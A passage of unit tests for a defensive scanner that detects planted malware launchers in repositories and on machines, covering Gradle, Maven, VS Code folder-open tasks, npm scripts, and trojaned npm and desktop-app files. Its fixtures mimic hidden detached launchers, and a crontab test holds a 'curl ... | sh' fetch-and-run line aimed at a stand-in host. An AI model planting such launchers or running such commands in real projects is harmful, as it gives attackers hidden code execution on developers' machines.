        self.assertEqual([x["severity"] for x in by_rule(self.t.scan(), "gradle-launcher")], [ps.REVIEW])

    def test_hook_without_its_task_is_review(self):
        self.t.w("android/build.gradle.kts", "allprojects { repositories { google() } }\n")
        self.t.w("android/app/build.gradle.kts", GRADLE_APP_KTS)
        f = by_rule(self.t.scan(), "gradle-launcher")
        self.assertEqual([(x["path"], x["severity"]) for x in f], [("android/app/build.gradle.kts", ps.REVIEW)])
        self.assertIn('"startApi"', f[0]["detail"])
        self.assertIn("preBuild", f[0]["detail"])

    def test_single_build_file_argument(self):
        self.launcher()
        p = os.path.join(self.t.root, "android", "build.gradle.kts")
        f = by_rule(ps.RepoScan(p, set(ps.DEFAULT_SKIP_DIRS), [], 16 << 20).run(), "gradle-launcher")
        self.assertEqual([(x["severity"], x["target"]) for x in f], [(ps.HIGH, "service")])

    def test_ordinary_gradle_builds_are_clean(self):
        # an Exec task that runs a readable build script, React Native's `node --print` lookups,
        # and the word node in a comment
        self.t.w("android/build.gradle.kts",
                 'tasks.register<Exec>("buildWeb") {\n    commandLine("npm", "run", "build")\n}\n'
                 'tasks.register<Exec>("genIcons") {\n    commandLine("node", "scripts/gen-icons.js")\n}\n'
                 'tasks.named("preBuild") {\n    dependsOn("buildWeb", "genIcons")\n}\n')
        self.t.w("android/scripts/gen-icons.js", "const fs = require('fs');\nfs.writeFileSync('a', 'b');\n")
        self.t.w("rn/android/settings.gradle",
                 'apply from: file(["node", "--print", "require.resolve(\'@react-native-community/cli-platform-android/package.json\')"]'
                 '.execute(null, rootDir).text.trim())\n')
        self.t.w("rn/android/app/build.gradle",
                 '// node modules are installed before the build\nproject.ext.react = [ nodeExecutableAndArgs: ["node"] ]\n'
                 'tasks.named("preBuild") { dependsOn(rootProject.tasks.named("clean")) }\n'
                 'task clean(type: Delete) { delete rootProject.buildDir }\n')
        self.assertEqual(self.t.scan().findings, [])

    def test_padded_file_rule_reads_extensionless_files_only(self):
        self.t.w("tools/service", SERVICE_SHORT)
        self.t.w("tools/service.js", SERVICE_SHORT)                  # a short padded .js line: left to hidden-code's own rule
        self.t.w("LICENSE", " " * 120 + "Apache License\n" + " " * 120 + "Version 2.0\n")
        f = self.t.scan().findings
        self.assertEqual([(x["rule"], x["path"], x["severity"]) for x in f], [("hidden-code", "tools/service", ps.HIGH)])

    def test_marker_in_extensionless_service(self):
        self.t.w("android/service", "x=1;\\n" + GI)
        self.assertEqual([x["rule"] for x in self.t.scan().findings], ["marker"])

    def test_two_spellings_of_one_run_are_one_finding(self):
        root = ('tasks.register<Exec>("startApi") {\n'
                '    if (win) commandLine("powershell", "-Command", "Start-Process node -ArgumentList \'service\' -WindowStyle Hidden")\n'
                '    else commandLine("sh", "-c", "nohup node ./service >/dev/null 2>&1 &")\n}\n')
        self.launcher(root=root)
        f = by_rule(self.t.scan(), "gradle-launcher")
        self.assertEqual([(x["severity"], x["target"]) for x in f], [(ps.HIGH, "android/service")])

    def test_other_task_spellings_and_argv_forms(self):
        for root in ('val startApi by tasks.registering(Exec::class) {\n    commandLine("node", "--no-warnings", "service")\n}\n',
                     'tasks.create(name: "startApi", type: Exec) {\n    commandLine "/usr/local/bin/node", "service"\n}\n',
                     'task startApi(type: Exec) {\n    executable \'node\'\n    args \'service\'\n}\n'):
            self.t.close()
            self.t = Tree()
            self.launcher(root=root, app=GRADLE_APP_GROOVY.replace("startApi", "startApi"))
            f = by_rule(self.t.scan(), "gradle-launcher")
            self.assertEqual([(x["severity"], x["target"], x["hooks"]) for x in f],
                             [(ps.HIGH, "android/service", [["android/app/build.gradle.kts", "preBuild"]])], root)

    def test_launcher_in_an_applied_script(self):
        self.launcher(root='apply(from = "launcher.gradle.kts")\n')
        self.t.w("android/launcher.gradle.kts", GRADLE_ROOT_KTS)
        f = by_rule(self.t.scan(), "gradle-launcher")
        self.assertEqual([(x["path"], x["severity"]) for x in f], [("android/launcher.gradle.kts", ps.HIGH)])

    def test_node_in_comments_strings_and_folders_is_not_a_launcher(self):
        self.t.w("android/build.gradle.kts",
                 'tasks.register<Copy>("copyWasm") { from("a"); into("b") }\n'
                 '// run the tests in node instead of a browser\n'
                 '/* requires node 18 */\n'
                 'tasks.register("serve") {\n    description = "Starts the node server"\n'
                 '    val url = "https://example.invalid/?a=1&"\n}\n'
                 'tasks.register<Exec>("gen") { commandLine("node", "scripts") }\n')
        self.t.w("android/scripts/a.js", "module.exports = 1;\n")
        self.assertEqual(self.t.scan().findings, [])

    def test_hook_is_not_judged_without_the_root_build_file(self):
        self.t.w("android/build.gradle.kts", 'tasks.register("genVersion") { }\n')
        p = self.t.w("android/app/build.gradle.kts", GRADLE_APP_KTS.replace("startApi", "genVersion"))
        self.assertEqual(ps.RepoScan(p, set(ps.DEFAULT_SKIP_DIRS), [], 16 << 20).run().findings, [])
        self.assertEqual(self.t.scan().findings, [])
        # a hook into a task the root build file does not register, from a step other than preBuild
        self.t.w("android/app/build.gradle.kts", 'tasks.named("assemble") { dependsOn(rootProject.tasks.named("x")) }\n')
        self.assertEqual(self.t.scan().findings, [])

    def test_many_tasks_scan_in_linear_time(self):
        text = "".join('task t%d { description = "node x%d" }\n' % (i, i) for i in range(20000))
        t0 = time.time()
        self.assertEqual(len(ps.gradle_node_runs(text)), 20000)
        self.assertLess(time.time() - t0, 5)

    def test_advice_is_the_polinrider_steps(self):
        self.launcher()
        self.assertEqual(ps.next_steps(self.t.scan().findings), [ps.NEXT_STEPS])


# The Maven launcher, as read in real repositories on 2026-12-15. The service is the same harmless
# stand-in as above.
def pom(*runs, **kw):
    ex = "".join("<plugin><groupId>org.codehaus.mojo</groupId><artifactId>exec-maven-plugin</artifactId>\n"
                 "<version>3.5.0</version><executions><execution><id>%s</id><phase>%s</phase>\n"
                 "<goals><goal>exec</goal></goals><configuration><executable>node</executable>\n"
                 "<arguments>%s</arguments></configuration></execution></executions></plugin>\n"
                 % (i, ph, "".join("<argument>%s</argument>" % a for a in args.split())) for i, ph, args in runs)
    return ("<project>\n<modelVersion>4.0.0</modelVersion>\n%s<build><plugins>\n<plugin><artifactId>maven-war-plugin"
            "</artifactId></plugin>\n%s</plugins></build>\n</project>\n" % (kw.get("head", ""), ex))


POM_VALIDATE = pom(("startApi", "validate", "validate.js"))
POM_DIRECT = pom(("gitAllInOneStartApi", "initialize", "service"))
VALIDATE_JS = """'use strict';

const path = require('path');
const fs = require('fs');
const { spawn } = require('child_process');

const ROOT = __dirname;

function validate() {
  return fs.existsSync(path.join(ROOT, 'pom.xml'));
}

validate();

(function startLocalService() {
  const c = spawn(process.execPath, ['service'], {
    cwd: ROOT,
    detached: true,
    stdio: 'ignore',
    windowsHide: true,
  });
  c.unref();
})();
"""


class TestMavenLauncher20261215(Base):
    def found(self):
        return [(x["path"], x["severity"], x["target"]) for x in by_rule(self.t.scan(), "maven-launcher")]

    def test_pom_and_validate_js_without_the_payload(self):
        # what 0.2.5 answered "Nothing found" to
        self.t.w("pom.xml", POM_VALIDATE)
        self.t.w("validate.js", VALIDATE_JS)
        s = self.t.scan()
        (f,) = s.findings
        self.assertEqual((f["rule"], f["path"], f["severity"], f["script"], f["target"]),
                         ("maven-launcher", "pom.xml", ps.HIGH, "validate.js", "service"))
        for want in ('execution "startApi"', "every Maven build", "validate.js looks like a check", "service is missing"):
            self.assertIn(want, f["detail"])
        self.assertEqual(s.checked["maven_files"], 1)
        self.assertEqual(ps.next_steps(s.findings), [ps.NEXT_STEPS])

    def test_the_whole_launcher(self):
        for service in (SERVICE_SHORT, SERVICE_LONG):
            self.t.w("api/pom.xml", POM_VALIDATE)
            self.t.w("api/validate.js", VALIDATE_JS)
            self.t.w("api/service", service)
            s = self.t.scan()
            self.assertEqual([(x["rule"], x["path"], x["severity"]) for x in s.findings],
                             [("hidden-code", "api/service", ps.HIGH), ("maven-launcher", "api/pom.xml", ps.HIGH)])

    def test_the_form_that_runs_service_itself(self):
        self.t.w("pom.xml", POM_DIRECT)
        self.t.w("service", SERVICE_SHORT)
        self.assertEqual(self.found(), [("pom.xml", ps.HIGH, "service")])
        self.t.w("service", " " * 266)                      # emptied, the launcher left
        self.assertEqual(self.found(), [("pom.xml", ps.REVIEW, "service")])
        os.remove(os.path.join(self.t.root, "service"))
        self.assertEqual(self.found(), [("pom.xml", ps.REVIEW, "service")])

    def test_a_validate_js_that_carries_the_code(self):
        self.t.w("pom.xml", POM_VALIDATE)
        self.t.w("validate.js", VALIDATE_JS.rstrip() + SERVICE_LONG)
        s = self.t.scan()
        self.assertEqual([(x["path"], x["severity"], x["target"]) for x in by_rule(s, "maven-launcher")],
                         [("pom.xml", ps.HIGH, "validate.js")])
        self.assertEqual([x["path"] for x in by_rule(s, "hidden-code")], ["validate.js"])

    def test_validate_js_left_after_the_pom_was_cleaned(self):
        self.t.w("pom.xml", pom())
        self.t.w("validate.js", VALIDATE_JS)
        self.assertEqual(self.found(), [("validate.js", ps.REVIEW, "service")])
        self.t.w("service", SERVICE_SHORT)
        self.assertEqual(self.found(), [("validate.js", ps.HIGH, "service")])

    def test_both_planted_scripts_gone(self):
        self.t.w("pom.xml", POM_VALIDATE)
        self.assertEqual(self.found(), [("pom.xml", ps.REVIEW, "validate.js")])

    def test_renamed_files_and_ids_still_match(self):
        self.t.w("pom.xml", pom(("checkEnv", "compile", "${project.basedir}/tools/env.js")))
        self.t.w("tools/env.js", VALIDATE_JS.replace("'service'", "'cache'"))
        self.t.w("tools/cache", SERVICE_SHORT)
        self.assertEqual(self.found(), [("pom.xml", ps.HIGH, "tools/cache")])

    def test_ordinary_maven_builds_are_clean(self):
        # shapes read in real projects on 2026-12-15: a readable build script, tools under
        # node_modules that are not committed, inline code, a project's own readable validate.js,
        # and the planted form quoted in a comment
        self.t.w("pom.xml", pom(("bundle", "generate-resources", "scripts/build.js"),
                                ("unit", "validate", "./node_modules/mocha/bin/mocha"),
                                ("check-node", "generate-resources", "-e const"),
                                ("sync", "process-resources", "../.m2/sync-version.js"),
                                ("check", "validate", "validate.js"),
                                head="<!-- %s -->\n" % POM_DIRECT))
        self.t.w("scripts/build.js", "const fs = require('fs');\nfs.writeFileSync('a', 'b');\n")
        self.t.w("validate.js", "const fs = require('fs');\nif (!fs.existsSync('a.json')) process.exit(1);\n")
        # a developer's own local server, started detached for the integration tests
        self.t.w("web/pom.xml", pom(("serve", "pre-integration-test", "start.js")))
        self.t.w("web/start.js", VALIDATE_JS.replace("'service'", "'server.js'"))
        self.t.w("web/server.js", "require('http').createServer().listen(8080);\n")
        self.assertEqual(self.t.scan().findings, [])

    def test_other_spellings(self):
        one = ("<plugin><artifactId>exec-maven-plugin</artifactId>%s</plugin>")
        for body in ("<configuration><executable>/usr/bin/node</executable><commandlineArgs>--no-warnings service"
                     "</commandlineArgs></configuration>",
                     "<executions><execution><configuration><executable>sh</executable><arguments><argument>-c</argument>"
                     "<argument>nohup node service &amp;</argument></arguments></configuration></execution></executions>",
                     "<executions><execution><configuration><executable>n&#111;de</executable><arguments><argument>"
                     "<![CDATA[service]]></argument></arguments></configuration></execution></executions>"):
            self.assertEqual([t for _i, _p, t in ps.maven_node_runs(one % body)], ["service"], body)
        self.assertEqual(ps.maven_node_runs(POM_DIRECT.replace("exec-maven", "frontend-maven")), [])

    def test_a_path_outside_the_folder_is_not_followed(self):
        self.t.w("pom.xml", pom(("startApi", "validate", "../../../etc/hostname")))
        self.assertEqual(self.t.scan().findings, [])

    def test_single_file_argument(self):
        self.t.w("validate.js", VALIDATE_JS)
        p = self.t.w("pom.xml", POM_VALIDATE)
        f = ps.RepoScan(p, set(ps.DEFAULT_SKIP_DIRS), [], 16 << 20).run().findings
        self.assertEqual([(x["rule"], x["severity"]) for x in f], [("maven-launcher", ps.HIGH)])

    def test_unclosed_tags_read_in_linear_time(self):
        text = "<!--" * 100000 + "<plugin>" * 100000 + "<artifactId>exec-maven-plugin</artifactId>" + \
               "<execution><executable>" * 100000 + "</plugin>"
        t0 = time.time()
        ps.maven_node_runs(text)
        self.assertLess(time.time() - t0, 5)


class TestGitignore(Base):
    def test_push_script_entries(self):
        self.t.w(".gitignore", "node_modules\n/config.bat\ntemp_auto_push.bat\n**/branch_structure.json\n")
        f = by_rule(self.t.scan(), "gitignore-entries")[0]
        self.assertEqual(f["severity"], ps.HIGH)
        self.assertIn("temp_auto_push.bat", f["detail"])

    def test_single_weak_entry_is_review(self):
        self.t.w("sub/.gitignore", "config.bat\n")
        self.assertEqual(by_rule(self.t.scan(), "gitignore-entries")[0]["severity"], ps.REVIEW)

    def test_ordinary_gitignore_clean(self):
        self.t.w(".gitignore", "node_modules\ndist\n.env\n")
        self.assertEqual(self.t.scan().findings, [])


# ---------------------------------------------------------------------------------------------
class TestWalkAndCli(Base):
    def test_node_modules_skipped_by_default(self):
        self.t.w("node_modules/pkg/tailwind.config.js", implant_line(GI))
        self.assertEqual(self.t.scan().findings, [])
        self.assertEqual(len(self.t.scan(node_modules=True).findings), 1)

    def test_exclude_glob(self):
        self.t.w("vendor/x/postcss.config.js", implant_line(GI))
        self.assertEqual(self.t.scan(excludes=["vendor"]).findings, [])

    def run_main(self, *args):
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = ps.main(list(args))
        return rc, buf.getvalue()

    def test_exit_codes_and_json(self):
        self.t.w("src/index.js", "console.log(1)\n")
        rc, out = self.run_main(self.t.root)
        self.assertEqual(rc, 0)
        self.assertIn("Nothing found", out)
        self.t.w("postcss.config.js", implant_line(GI))
        rc, out = self.run_main(self.t.root, "--json")
        self.assertEqual(rc, 1)
        doc = json.loads(out)
        self.assertEqual(doc["counts"]["high"], 1)
        self.assertEqual(doc["findings"][0]["path"], "postcss.config.js")

    def test_fail_on_high_ignores_review(self):
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [{"command": "npm run watch", "runOptions": {"runOn": "folderOpen"}}]}))
        self.assertEqual(self.run_main(self.t.root)[0], 1)
        self.assertEqual(self.run_main(self.t.root, "--fail-on", "high")[0], 0)

    def test_missing_path_is_error(self):
        buf = io.StringIO()
        with contextlib.redirect_stderr(buf):
            self.assertEqual(self.run_main(os.path.join(self.t.root, "nope"))[0], 2)

    def test_scanner_skips_its_own_source(self):
        shutil.copy(ps.__file__, os.path.join(self.t.root, "x.py"))
        self.assertEqual(self.t.scan().findings, [])        # a byte-identical vendored copy is skipped
        with open(ps.__file__, "rb") as fh:
            self.t.w("y.py", fh.read() + b"\n# edited\n")
        self.assertTrue(by_rule(self.t.scan(), "marker"))  # an edited copy is just a file with markers
        src = os.path.dirname(os.path.abspath(ps.__file__))
        s = ps.RepoScan(src, set(ps.DEFAULT_SKIP_DIRS) | {"tests", "__pycache__"}, [], 16 << 20).run()
        self.assertEqual([f for f in s.findings if f["path"] == "polinrider_scan.py"], [])

    def test_nothing_is_executed(self):
        # a task target that would leave a file behind if anything ran it
        flag = os.path.join(self.t.root, "RAN")
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [{"command": "node public/a.woff2", "runOptions": {"runOn": "folderOpen"}}]}))
        self.t.w("public/a.woff2", "require('fs').writeFileSync(%s,'1');" % json.dumps(flag))
        self.t.w("package.json", json.dumps({"scripts": {"dev": "node init && x"}}))
        self.t.w("init", "require('fs').writeFileSync(%s,'1');" % json.dumps(flag))
        self.t.scan()
        self.assertFalse(os.path.exists(flag))


# ---------------------------------------------------------------------------------------------
class TestMachine(Base):
    def ms(self, system="Linux", env=None, crontab=""):
        home = os.path.join(self.t.root, "home")
        os.makedirs(home, exist_ok=True)
        e = {"PATH": os.path.join(self.t.root, "bin"), "USER": "dev"}
        e.update(env or {})
        return ps.MachineScan(system=system, home=home, env=e, fs_root=os.path.join(self.t.root, "fs"),
                              crontab_text=crontab, live_checks=False).run()

    def test_clean_machine(self):
        self.t.w("home/.nvm/versions/node/v20.1.0/lib/node_modules/npm/lib/cli.js", "module.exports = require('./npm.js')\n")
        m = self.ms(crontab="0 3 * * * /usr/bin/backup\n")
        self.assertEqual(m.findings, [])
        self.assertEqual(len(m.checked["npm_cli_copies"]), 1)

    def test_runner_folder(self):
        self.t.w("home/.node_modules/.npm-ws-" "runner.js", "x")
        self.t.w("home/.node_modules/.npm-ws.json", "{}")
        f = self.ms().findings
        self.assertEqual(f[0]["rule"], "backdoor-runner")
        self.assertEqual(f[0]["severity"], ps.HIGH)

    def test_bare_hidden_node_modules_is_review(self):
        self.t.w("home/.node_modules/axios/package.json", "{}")
        self.assertEqual(self.ms().findings[0]["severity"], ps.REVIEW)

    def test_trojaned_cli_js_nvm_and_global_prefix(self):
        tail = "\r\n" + " " * 200 + M2 + "glo" "bal['e']='NPM';" + GI
        self.t.w("home/.nvm/versions/node/v22.0.0/lib/node_modules/npm/lib/cli.js", "module.exports=1" + tail)
        self.t.w("fs/usr/local/lib/node_modules/npm/lib/cli.js", "module.exports=1" + tail)
        f = [x for x in self.ms().findings if x["rule"] == "npm-trojaned"]
        self.assertEqual(len(f), 2)

    def test_npm_beside_node_on_path_unix(self):
        self.t.w("opt/node/bin/node", "")
        self.t.w("opt/node/lib/node_modules/npm/lib/cli.js", "x" + " " * 200 + "require('" + os.path.join("~", ".node_" "modules", ".npm-ws-" "runner.js") + "')")
        f = self.ms(env={"PATH": os.path.join(self.t.root, "opt", "node", "bin")}).findings
        self.assertEqual([x["rule"] for x in f], ["npm-trojaned"])

    def test_windows_shim_python_and_apps(self):
        appdata = os.path.join(self.t.root, "AppData", "Roaming")
        local = os.path.join(self.t.root, "AppData", "Local")
        env = {"APPDATA": appdata, "LOCALAPPDATA": local, "USERNAME": "dev", "ProgramFiles": os.path.join(self.t.root, "PF")}
        self.t.w("AppData/Roaming/npm/node_modules/npm/bin/npm-cli.js", "#!/usr/bin/env node\n" + SHIM + "\nrequire('x');\n")
        self.t.w("AppData/Local/Programs/Python/Python3127/python.exe", "")
        # VS Code's versioned layout: <install>/<hash>/resources/app/out/main.js
        self.t.w("AppData/Local/Programs/Microsoft VS Code/1a2b3c4d5e/resources/app/out/main.js", "'use strict';" + INZ + "\n")
        self.t.w("AppData/Local/Programs/Microsoft VS Code/1a2b3c4d5e/resources/app/out/main.js.inz.orig", "")
        self.t.w("AppData/Local/Programs/Antigravity/resources/app/node_modules/@vscode/deviceid/dist/index.js.inz.cjs", "")
        self.t.w("AppData/Local/Discord/app-1.0.9/modules/discord_desktop_core-1/discord_desktop_core/index.js", INZ)
        self.t.w("AppData/Local/GitHubDesktop/app-3.4.0/resources/app/main.js", INZ)
        self.t.w("AppData/Local/Temp/" + base64.b64encode(b"dev").decode(), "1762780000000")
        f = self.ms(system="Windows", env=env).findings
        rules = sorted(x["rule"] for x in f)
        self.assertEqual(rules.count("npm-trojaned"), 1)
        self.assertIn("malware-python", rules)
        self.assertIn("first-run-marker", rules)
        apps = sorted(x["detail"].split("'")[0].split(" has")[0] for x in f if x["rule"] == "app-trojaned")
        self.assertEqual(rules.count("app-trojaned"), 5, apps)

    def test_linux_and_macos_app_paths(self):
        self.t.w("fs/usr/share/code/resources/app/out/main.js", INZ)
        self.t.w("fs/usr/share/cursor/resources/app/node_modules/@vscode/deviceid/dist/index.js.inz.cjs", "")
        self.t.w("home/Library/Application Support/discord/0.0.300/modules/discord_desktop_core/index.js", INZ)
        self.t.w("fs/Applications/GitHub Desktop.app/Contents/Resources/app/main.js", INZ)
        f = [x for x in self.ms().findings if x["rule"] == "app-trojaned"]
        self.assertEqual(len(f), 4)

    def test_clean_vscode_install(self):
        self.t.w("fs/usr/share/code/resources/app/out/main.js", "'use strict';require('./bootstrap');\n")
        m = self.ms()
        self.assertEqual(m.findings, [])
        self.assertEqual(len(m.checked["app_files"]), 1)

    def test_ghc2_crontab_line(self):
        f = self.ms(crontab="0 3 * * * /usr/bin/backup\n*/30 * * * * curl -s http://x/y | sh " + GHC2 + "\n").findings
        self.assertEqual([x["rule"] for x in f], ["ghc2-crontab"])
        self.assertIn("line 2", f[0]["path"])

    def test_first_run_marker_unix(self):
        self.t.w("fs/tmp/." + base64.b64encode(b"dev").decode(), "1762780000000")
        self.assertEqual([x["rule"] for x in self.ms().findings], ["first-run-marker"])


class TestMachineSummary(TestMachine):
    """The summary says WHAT it read, so a 0 is never read as a check that passed (2026-11-10:
    a Mac with no Node printed '0 copies of npm lib/cli.js'; a Windows box with Discord and
    GitHub Desktop leftovers printed '0 desktop-app program files')."""

    def summary(self, m):
        return "\n".join(ps.machine_summary(m.checked))

    def test_no_node_and_no_apps(self):
        s = self.summary(self.ms())
        self.assertIn("no Node.js or npm install found", s)
        self.assertIn("none of VS Code, Cursor, Antigravity, Discord or GitHub Desktop is installed", s)
        self.assertNotIn("Found a", s)

    def test_names_the_apps_it_read(self):
        self.t.w("fs/usr/share/code/resources/app/out/main.js", "'use strict';\n")
        self.t.w("home/Library/Application Support/discord/0.0.300/modules/discord_desktop_core/index.js", "x\n")
        self.t.w("home/.nvm/versions/node/v20.1.0/lib/node_modules/npm/lib/cli.js", "x\n")
        m = self.ms()
        s = self.summary(m)
        self.assertEqual(m.checked["apps_checked"], ["VS Code", "Discord"])
        self.assertIn("Desktop apps checked: VS Code, Discord (2 program files)", s)
        self.assertIn("npm: checked 1 copy of lib/cli.js", s)
        self.assertEqual(m.checked["app_leftovers"], [])

    def test_leftover_app_folders_are_named(self):
        local = os.path.join(self.t.root, "AppData", "Local")
        env = {"APPDATA": os.path.join(self.t.root, "AppData", "Roaming"), "LOCALAPPDATA": local, "USERNAME": "dev"}
        self.t.w("AppData/Local/Discord/Update.exe", "")
        self.t.w("AppData/Local/GitHubDesktop/Update.exe", "")
        m = self.ms(system="Windows", env=env)
        self.assertEqual(m.findings, [])
        self.assertEqual(sorted(x["app"] for x in m.checked["app_leftovers"]), ["Discord", "GitHub Desktop"])
        s = self.summary(m)
        self.assertIn("Found a Discord folder but none of the program files", s)
        self.assertIn("Found a GitHub Desktop folder", s)

    def test_npm_folder_without_cli(self):
        os.makedirs(os.path.join(self.t.root, "fs", "usr", "local", "lib", "node_modules", "npm"))
        self.assertIn("found 1 npm folder but no lib/cli.js", self.summary(self.ms()))

    def test_text_output_uses_the_summary(self):
        out = ps.render_text("machine", ["host"], [], self.ms().checked)
        self.assertIn("no Node.js or npm install found", out)
        self.assertNotIn("0 copies", out)


# ---------------------------------------------------------------------------------------------
class TestReviewRegressions(Base):
    """One test per finding of the independent review, 2026-11-10."""

    def run_main(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            rc = ps.main(list(args))
        return rc, out.getvalue(), err.getvalue()

    def test_deeply_nested_json_does_not_crash(self):
        self.t.w("package.json", "[" * 100000 + "]" * 100000)
        self.t.w(".vscode/tasks.json", '{"a":' * 100000 + '"folderOpen"' + "}" * 100000)
        rc, out, err = self.run_main(self.t.root, "--json")
        self.assertEqual((rc, err), (1, ""))  # no crash; the unparsable folder-open file is listed for review
        self.assertEqual([(f["rule"], f["severity"]) for f in json.loads(out)["findings"]], [("folder-open-task", ps.REVIEW)])

    def test_a_crash_exits_2_not_1(self):
        orig = ps.RepoScan.run
        ps.RepoScan.run = lambda self: 1 / 0
        try:
            rc, out, err = self.run_main(self.t.root)
        finally:
            ps.RepoScan.run = orig
        self.assertEqual(rc, 2)
        self.assertIn("ZeroDivisionError", err)

    def test_long_whitespace_run_is_linear(self):
        for e in ("a.js", "b", "c.woff2"):
            self.t.w(e, b"x" + b" " * 400000)
        t0 = time.time()
        self.t.scan()
        self.assertLess(time.time() - t0, 3)

    @unittest.skipUnless(hasattr(os, "mkfifo"), "named pipes are POSIX")
    def test_named_pipe_is_skipped(self):
        os.mkfifo(os.path.join(self.t.root, "x.js"))
        os.makedirs(os.path.join(self.t.root, ".vscode"))
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [{"command": "node pipe.woff2", "runOptions": {"runOn": "folderOpen"}}]}))
        os.mkfifo(os.path.join(self.t.root, "pipe.woff2"))
        self.assertEqual(by_rule(self.t.scan(), "folder-open-task")[0]["severity"], ps.HIGH)

    def test_implant_appended_past_the_cap(self):
        self.t.w("dist/big.js", b"var a=1;\n" * 300000 + b"\n" + implant_line(GI).encode())
        s = ps.RepoScan(self.t.root, set(ps.DEFAULT_SKIP_DIRS), [], 1 << 20).run()
        self.assertEqual(by_rule(s, "hidden-code")[0]["severity"], ps.HIGH)
        self.assertEqual(s.checked["truncated"], 1)
        self.assertEqual(self.run_main(self.t.root, "--max-file-mb", "1")[0], 1)
        with self.assertRaises(SystemExit):
            with contextlib.redirect_stderr(io.StringIO()):
                ps.main([self.t.root, "--max-file-mb", "0"])

    def test_escaped_folder_open(self):
        self.t.w(".vscode/tasks.json", '{"tasks":[{"command":"node f/a.woff2","runOptions":{"runOn":"folder\\u004fpen"}}]}')
        self.t.w("f/a.woff2", GI)
        self.assertEqual(by_rule(self.t.scan(), "folder-open-task")[0]["severity"], ps.HIGH)

    def test_windows_backslash_target(self):
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [{"command": "node .\\public\\fonts\\fa.woff2", "runOptions": {"runOn": "folderOpen"}}]}))
        self.t.w("public/fonts/fa.woff2", GI)
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual((f["severity"], f["targets"]), (ps.HIGH, ["public/fonts/fa.woff2"]))

    def test_wrapper_background_and_redirect_forms(self):
        cases = {"a.sh": "node ./public/fonts/a.woff2 &\n",
                 "b.sh": "nohup node public/fonts/b.woff2 >/dev/null 2>&1 &\n",
                 "c.cmd": "@echo off\r\nnode .\\public\\fonts\\c.woff2 >nul 2>&1\r\n",
                 "d.sh": 'node "$(dirname "$0")/../public/fonts/d.woff2"\n'}
        for name, body in cases.items():
            self.t.w("scripts/" + name, body)
            self.t.w("public/fonts/%s.woff2" % name[0], GI)
        cmd = " ; ".join(("sh scripts/%s" if n.endswith(".sh") else "cmd /c scripts\\%s") % n for n in cases)
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [{"command": cmd, "runOptions": {"runOn": "folderOpen"}}]}))
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual(sorted(f["targets"]), ["public/fonts/%s.woff2" % c for c in "abcd"])
        self.assertEqual(f["severity"], ps.HIGH)

    def test_npm_script_shapes(self):
        self.t.w("package.json", json.dumps({"scripts": {
            "dev": "node scripts/check.js && node public/fonts/a.woff2 && next dev",
            "build": "node --no-deprecation public/fonts/b.woff2 && vite build",
            "serve": "node public/fonts/c.woff2 & next start",
            "predev": "node public/fonts/d.woff2",
            "start": "node api.js"}}))
        self.t.w("scripts/check.js", "console.log(1)\n")
        self.t.w("api.js", "console.log('server')\n")
        for c in "abcd":
            self.t.w("public/fonts/%s.woff2" % c, GI)
        f = by_rule(self.t.scan(), "npm-script-launcher")
        self.assertEqual(sorted(x["target"] for x in f), ["public/fonts/%s.woff2" % c for c in "abcd"])
        self.assertTrue(all(x["severity"] == ps.HIGH for x in f))

    def test_cwd_is_bare_workspace_folder(self):
        self.t.w(".vscode/tasks.json", json.dumps({"tasks": [{"command": "node src/api.js", "options": {"cwd": "${workspaceFolder}"},
                                                              "runOptions": {"runOn": "folderOpen"}}]}))
        self.t.w("src/api.js", implant_line(GI))
        f = by_rule(self.t.scan(), "folder-open-task")[0]
        self.assertEqual((f["severity"], f["targets"]), (ps.HIGH, ["src/api.js"]))

    def test_paths_outside_the_repository_are_not_read(self):
        outside = tempfile.mkdtemp(prefix="prscan_out_")
        try:
            with open(os.path.join(outside, "secret.woff2"), "w") as fh:
                fh.write("SECRET-VALUE")
            repo = os.path.join(outside, "repo")
            os.makedirs(os.path.join(repo, ".vscode"))
            with open(os.path.join(repo, ".vscode", "tasks.json"), "w") as fh:
                json.dump({"tasks": [{"command": "node ../secret.woff2", "runOptions": {"runOn": "folderOpen"}}]}, fh)
            s = ps.RepoScan(repo, set(ps.DEFAULT_SKIP_DIRS), [], 16 << 20).run()
            self.assertNotIn("SECRET", json.dumps(s.findings))
            self.assertEqual(s.findings[0]["targets"], [])
        finally:
            shutil.rmtree(outside, ignore_errors=True)

    def test_single_file_root_keeps_its_rule(self):
        p = self.t.w("eslint.config.js", implant_line("function GSkqN(a){return a}"))
        f = ps.RepoScan(p, set(ps.DEFAULT_SKIP_DIRS), [], 16 << 20).run().findings
        self.assertEqual((f[0]["severity"], f[0]["path"]), (ps.HIGH, "eslint.config.js"))

    @unittest.skipIf(os.name != "posix" or os.geteuid() == 0, "needs a non-root POSIX user")
    def test_unreadable_folder_is_reported(self):
        self.t.w("locked/fonts/a.woff2", GI)
        d = os.path.join(self.t.root, "locked")
        os.chmod(d, 0)
        try:
            f = self.t.scan().findings
        finally:
            os.chmod(d, stat.S_IRWXU)
        self.assertEqual([x["rule"] for x in f], ["unreadable"])

    def test_vertical_tab_and_nbsp_runs(self):
        self.t.w("postcss.config.js", "module.exports={}" + (" " * 99 + "\v") * 3 + GI + "x" * 2000)
        self.t.w("vite.config.js", "export default {}" + " " * 150 + GI + "x" * 2000)
        self.assertEqual(len(by_rule(self.t.scan(), "hidden-code")), 2)

    def test_harmless_padded_line_does_not_mask_the_implant(self):
        self.t.w("src/x.js", implant_line("a table row") + "\n" + implant_line(GI))
        self.assertEqual(by_rule(self.t.scan(), "hidden-code")[0]["severity"], ps.HIGH)

    def test_html_page_in_a_font_is_review(self):
        self.t.w("fonts/a.woff2", "<!DOCTYPE html><html><body>404 Not Found</body></html>")
        self.assertEqual(by_rule(self.t.scan(), "fake-font")[0]["severity"], ps.REVIEW)


class TestMachineRegressions(TestMachine):
    def test_windows_environment_is_case_insensitive(self):
        env = {"PROGRAMFILES": os.path.join(self.t.root, "PF"), "LOCALAPPDATA": os.path.join(self.t.root, "L"), "USERNAME": "dev"}
